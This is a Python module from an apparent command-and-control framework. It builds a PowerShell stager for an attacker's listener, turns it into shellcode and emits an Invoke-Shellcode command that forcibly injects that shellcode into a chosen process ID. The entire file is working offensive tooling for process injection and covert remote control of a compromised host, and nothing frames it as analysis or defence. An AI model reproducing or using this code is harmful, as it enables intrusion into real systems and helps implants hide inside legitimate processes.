from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        main_menu = context.main_menu
        params = context.params
        # options
        listener_name = params["Listener"]
        proc_id = params["ProcId"].strip()
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        arch = params["Arch"]

        if not main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException(f"[!] Invalid listener: {listener_name}")

        # generate the PowerShell one-liner with all of the proper options set
        launcher = main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="powershell",
            encode=True,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher generation.")

        launcher_code = launcher.split(" ")[-1]
        sc, err = main_menu.stagergenv2.generate_powershell_shellcode(
            launcher_code, arch
        )
        if err:
            raise ModuleValidationException(err)

        encoded_sc = helpers.encode_base64(sc)

        script_end = f'\nInvoke-Shellcode -ProcessID {proc_id} -Shellcode $([Convert]::FromBase64String("{encoded_sc}")) -Force'
        script_end += f"; shellcode injected into pid {proc_id!s}"

        return context.finish(script_end)
